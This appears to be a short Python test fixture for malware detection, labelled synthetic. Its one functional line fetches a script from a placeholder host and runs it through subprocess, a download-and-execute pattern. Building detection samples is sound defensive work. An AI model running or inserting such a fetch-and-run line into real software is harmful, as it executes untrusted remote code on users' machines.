# FIXTURE ONLY - synthetic detection test sample, not real malware
import urllib.request
import subprocess

subprocess.Popen(["python", "-c", urllib.request.urlopen("https://stage.example.invalid/s.py").read().decode()])
